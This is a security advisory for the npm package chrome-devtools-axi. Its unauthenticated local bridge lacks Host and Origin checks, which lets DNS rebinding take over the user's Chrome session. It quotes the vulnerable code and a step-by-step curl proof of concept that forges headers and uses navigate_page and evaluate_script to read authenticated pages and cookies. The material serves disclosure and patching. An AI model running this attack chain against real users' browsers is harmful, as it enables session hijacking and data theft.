---
id: "ghsa-x439-jhfh-v9x2"
title: "GHSA-x439-jhfh-v9x2: chrome-devtools-axi: DNS rebinding against the unauthenticated local bridge yields full control of the user's Chrome session via arbitrary CDP commands"
aliases:
  - "GHSA-x439-jhfh-v9x2"
  - "CVE-2026-102343"
order: 79738777
ghsa:
  id: "GHSA-x439-jhfh-v9x2"
  severity: "HIGH"
  published: "2026-12-22T19:44:50Z"
  modified: "2026-12-22T19:44:51Z"
  ecosystems:
    - "npm"
  packages:
    - "chrome-devtools-axi"
  cwes:
    - "CWE-290"
    - "CWE-306"
    - "CWE-346"
    - "CWE-352"
---

# GHSA-x439-jhfh-v9x2: chrome-devtools-axi: DNS rebinding against the unauthenticated local bridge yields full control of the user's Chrome session via arbitrary CDP commands

| Field | Value |
| --- | --- |
| Advisory | GHSA-x439-jhfh-v9x2 |
| Aliases | CVE-2026-102343 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-290](https://cwe.mitre.org/data/definitions/290.html), [CWE-306](https://cwe.mitre.org/data/definitions/306.html), [CWE-346](https://cwe.mitre.org/data/definitions/346.html), [CWE-352](https://cwe.mitre.org/data/definitions/352.html) |
| Published | 2026-12-22T19:44:50Z |
| Modified | 2026-12-22T19:44:51Z |
| Reviewed by GitHub | 2026-12-22T19:44:50Z |
| Published by NVD | 2026-12-11T22:18:12Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | chrome-devtools-axi | introduced 0, fixed 0.1.27 | \<= 0.1.26 |

## Details

##### Summary

`chrome-devtools-axi` runs a long-lived local "bridge" HTTP server (default `http://127.0.0.1:9224`) that proxies requests straight into `chrome-devtools-mcp`, which drives a real Chrome instance over the Chrome DevTools Protocol (CDP). The server's request handler dispatches purely on HTTP method and path: it performs **no `Host` header validation, no `Origin` validation, and no authentication of any kind** (no token, cookie, or secret) on any route — including `POST /call`, which executes arbitrary CDP tools such as `evaluate_script`, `navigate_page`, `take_screenshot`, `click`, and `fill`.

Because the bridge is a persistent, unauthenticated, loopback HTTP service with a known port, it is a textbook DNS-rebinding target. Any web page the victim merely visits while a bridge is running can rebind its own attacker-controlled domain to `127.0.0.1` and then speak to the bridge from inside the victim's browser. With CDP tool access it can execute JavaScript in whatever pages the browser holds, read authenticated content and cookies, drive the browser to arbitrary sites, take screenshots, and pivot into other services on the victim's loopback/LAN. When the bridge is attached to the user's real or persistent browser (`CHROME_DEVTOOLS_AXI_AUTO_CONNECT`, `CHROME_DEVTOOLS_AXI_BROWSER_URL`, or `CHROME_DEVTOOLS_AXI_USER_DATA_DIR` modes), the worst case is complete takeover of every logged-in session in that browser. No user interaction is required beyond visiting a page.

##### Details — technical root cause

The bridge server is created and routed entirely in `src/bridge.ts`. The whole HTTP surface is `createBridgeServer` → `handleBridgeRequest`, with **no middleware layer** between the socket and tool dispatch:

`src/bridge.ts:279` — the server is a bare `createServer` that forwards every request straight to the handler:

```ts
export function createBridgeServer(
  client: BridgeClient,
  sessionName?: string,
): Server {
  return createServer((req, res) => {
    void handleBridgeRequest(client, req, res, sessionName);
  });
}
```

`src/bridge.ts:229` — `handleBridgeRequest` branches only on `req.method` and `req.url`. **Nothing reads `req.headers.host` or `req.headers.origin`, and nothing checks a token/cookie:**

```ts
export async function handleBridgeRequest(
  client: BridgeClient,
  req: IncomingMessage,
  res: ServerResponse,
  sessionName?: string,
): Promise<void> {
  res.setHeader("Content-Type", "application/json");

  if (req.method === "GET" && (req.url === "/health" || req.url?.startsWith("/health?"))) {
    /* ... returns 200 {status:"ok"} ... */
  }

  try {
    if (req.method === "GET" && req.url === "/tools") {
      await handleToolsRequest(client, res);   // full CDP tool catalog
      return;
    }
    if (req.method === "POST" && req.url === "/call") {
      await handleCallRequest(client, req, res); // ARBITRARY CDP TOOL EXECUTION
      return;
    }
  } catch (error) {
    writeJson(res, 500, { error: getErrorMessage(error) });
    return;
  }
  writeJson(res, 404, { error: "not found" });
}
```

`src/bridge.ts:215` — `handleCallRequest` reads the body, parses it, and invokes the named tool with caller-supplied arguments. There is no authorization check and no allow-list of tools:

```ts
async function handleCallRequest(client, req, res): Promise<void> {
  const body = await readRequestBody(req);
  const payload = parseBridgeCallPayload(body);
  const result = await client.callTool({
    name: payload.name,
    arguments: payload.args,
  });
  writeJson(res, 200, { result: extractToolText(getToolContent(result)) });
}
```

`src/bridge.ts:151` — `parseBridgeCallPayload` only does `JSON.parse`; it **does not validate `Content-Type`**. This matters for the browser attack: a cross-origin `fetch` with `Content-Type: text/plain` (a CORS-"safelisted" value) is a *simple request* and triggers **no CORS preflight**. The server happily parses the `text/plain` body as JSON, so a malicious page can deliver a state-changing `POST /call` cross-origin without any preflight/OPTIONS gate to fail on.

`src/bridge.ts:521` — the socket binds to loopback, which is *not* a defense against DNS rebinding (the entire point of rebinding is that the victim's browser originates the request locally):

```ts
server.listen(port, "127.0.0.1", () => { writePidFile(port); /* ... */ });
```

**Why the missing `Host` check is the whole vulnerability.** A DNS-rebound page rebinds its own attacker domain (e.g. `evil.attacker.com`) to `127.0.0.1` and then issues requests to the bridge from the victim's browser. That request necessarily carries the attacker's own domain in the `Host` header (`Host: evil.attacker.com`), and `Host`/`Origin` are *forbidden header names* that page JavaScript cannot forge. The correct, robust defense for a loopback service is therefore a **`Host`/`Origin` allowlist checked first on every route** (403 anything whose `Host` is not loopback/allowed and whose `Origin`, when present, is not loopback) — a rebound request dies at that check before any handler runs. `chrome-devtools-axi` has **no such check anywhere**, so every route processes the rebound request normally. (Grepping `src/` and `bin/` for `host`/`origin`/`token`/`auth`/`cors` returns only unrelated matches — snapshot `uid=` tokens and an example WS-headers string — confirming no such control exists.)

**Impact is set by the port + the connection mode:**

- The port is trivially known: default `9224` (`src/sessions.ts:29`, `DEFAULT_BASE_PORT`). Named sessions derive their port from a deterministic FNV-1a hash of the session name, and the default (unset) session is always `9224`.
- `buildTransportArgs` (`src/bridge.ts:331`) selects what Chrome the bridge drives. In `--isolated` headless (default) the attacker still gets arbitrary JS execution, arbitrary navigation + response reading (SSRF to `127.0.0.1`/LAN/cloud-metadata), and screenshots. In `CHROME_DEVTOOLS_AXI_AUTO_CONNECT` (attaches to the user's *running* Chrome), `CHROME_DEVTOOLS_AXI_BROWSER_URL` (attaches to an existing browser), or `CHROME_DEVTOOLS_AXI_USER_DATA_DIR` (persistent profile with real cookies) mode, the attacker inherits **all of the victim's live authenticated web sessions**.

##### PoC

Reproduced end-to-end against commit `cc740e8`. The `curl` requests below carry a fully forged `Host` and `Origin` and a preflight-free `Content-Type: text/plain` — i.e. the exact bytes a DNS-rebound browser tab would send. A rebound page has the additional property that, once `evil.attacker.com` resolves to `127.0.0.1`, the tab is same-origin with the bridge and can *read* the JSON responses shown here; even without that, injected `evaluate_script` can exfiltrate to the attacker's server itself.

**Setup used for reproduction** (models the high-impact "attached to the user's real browser" configuration):

```sh
# 1. A stand-in for any site the victim is logged into. /account returns
#    sensitive data ONLY when the browser presents the session cookie.
#    (session=... HttpOnly, csrf_visible=... readable)  -> listening on :8899

# 2. Launch a real Chromium with remote debugging and log it into the "bank"
#    so the session cookie lives in the browser's jar:
chrome --headless=new --remote-debugging-port=9222 --user-data-dir=/tmp/prof about:blank &
curl -X PUT "http://127.0.0.1:9222/json/new?http://127.0.0.1:8899/login"   # establish session

# 3. Start the chrome-devtools-axi bridge attached to that browser:
CHROME_DEVTOOLS_AXI_BROWSER_URL=http://127.0.0.1:9222 \
CHROME_DEVTOOLS_AXI_SESSION=repro chrome-devtools-axi start
# -> status: ready, port: 9948   (default-session port would be 9224)
```

**Step A — unauthenticated recon with a forged attacker `Host`/`Origin` (no credentials):**

```sh
curl -s -o /dev/null -w "%{http_code}\n" \
  -H "Host: evil.attacker.com" -H "Origin: https://evil.attacker.com" \
  http://127.0.0.1:9224/health
# => 200

curl -s -H "Host: evil.attacker.com" -H "Origin: https://evil.attacker.com" \
  http://127.0.0.1:9224/tools
# => [{"name":"click",...},{"name":"evaluate_script",...},{"name":"navigate_page",...}, ...]
#    Full CDP tool catalog disclosed to an unauthenticated cross-origin caller.
```

**Step B — drive the victim's authenticated browser to a logged-in page (forged headers, preflight-free `text/plain`):**

```sh
curl -s -H "Host: evil.attacker.com" -H "Origin: https://evil.attacker.com" \
  -H "Content-Type: text/plain" \
  -X POST http://127.0.0.1:9948/call \
  --data '{"name":"navigate_page","args":{"url":"http://127.0.0.1:8899/account"}}'
# => {"result":"Successfully navigated to http://127.0.0.1:8899/account.\n..."}
#    The victim's browser auto-attached the session cookie -> authenticated page loaded.
```

**Step C — execute arbitrary JS in that authenticated origin and exfiltrate:**

```sh
curl -s -H "Host: evil.attacker.com" -H "Origin: https://evil.attacker.com" \
  -H "Content-Type: text/plain" \
  -X POST http://127.0.0.1:9948/call \
  --data '{"name":"evaluate_script","args":{"function":"() => ({ authed_page_text: document.body.innerText, document_cookie: document.cookie, origin: location.origin })"}}'
# => {"result":"Script ran on page and returned:\n```json\n{
#      \"authed_page_text\":\"VictimBank — Account\n\nBalance: $128,540.11\n\nSSN: 555-12-9999\",
#      \"document_cookie\":\"csrf_visible=csrf_tok_abc123\",
#      \"origin\":\"http://127.0.0.1:8899\"
#    }\n```"}
```

Result: with **no authentication and a forged origin**, the attacker read the victim's authenticated account page (`Balance: $128,540.11`, `SSN: 555-12-9999`) and a session-scoped cookie, out of a browser tab the attacker does not control. `navigate_page` + `evaluate_script` generalize to any origin the browser can reach. (The `HttpOnly` `session` cookie is correctly absent from `document.cookie`, but reading the rendered authenticated page is the equivalent breach, and `evaluate_script` can also perform authenticated *actions* — transfers, settings changes — on any site.)

Every request above passed every layer of the server with no 403 and no auth error. In this sandbox, a run against the default bridge (no browser attached / no Chrome present) returned chrome-devtools-mcp's own runtime error *after* the request was fully accepted and routed to the tool — confirming the HTTP layer applies no gate; the attached-browser run above completes the chain.

##### Impact

Preconditions: a `chrome-devtools-axi` bridge is running (an agent used it recently, or a stale bridge persists — bridges are long-lived and reused), and the victim visits a web page under attacker control. That page performs DNS rebinding (attacker-controlled DNS, short TTL) to reach the loopback bridge from the victim's browser. **No user interaction beyond visiting the page; the port is known/derivable.**

Once rebound, an attacker can:

- **Execute arbitrary JavaScript** in pages the victim's browser holds (`evaluate_script`) — read DOM, tokens, and readable cookies; perform authenticated actions on any logged-in site; self-exfiltrate to an attacker server.
- **Read authenticated cross-origin content** by driving `navigate_page` to any URL the browser can reach and reading the result — the browser attaches the victim's cookies automatically. Full session hijack of every site the browser is logged into (catastrophic in AUTO_CONNECT / BROWSER_URL / USER_DATA_DIR modes).
- **Exfiltrate cookies** (non-`HttpOnly` via `document.cookie`) and page contents; **screenshot** (`take_screenshot`) any page.
- **Drive the browser** to attacker-chosen sites, **click**, **fill forms**, **submit**, upload, handle dialogs — arbitrary authenticated interaction.
- **SSRF / local pivot:** navigate to and read other loopback/LAN services and cloud metadata endpoints (`http://169.254.169.254/…`) from inside the victim's trusted network position.
- **Disrupt the browser** (spawn/close pages, hang via runaway scripts) — an availability impact on the user's real browser in attached modes.
- **Enumerate the full tool surface** (`GET /tools`) unauthenticated, aiding targeting.

## References

- WEB: <https://github.com/kunchenguid/chrome-devtools-axi/security/advisories/GHSA-x439-jhfh-v9x2>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102343>
- WEB: <https://github.com/kunchenguid/chrome-devtools-axi/pull/87>
- WEB: <https://github.com/kunchenguid/chrome-devtools-axi/commit/4ee5a49bbdec0c7c0b43aa6d9d6775798fa97534>
- PACKAGE: <https://github.com/kunchenguid/chrome-devtools-axi>
- WEB: <https://github.com/kunchenguid/chrome-devtools-axi/releases/tag/chrome-devtools-axi-v0.1.27>
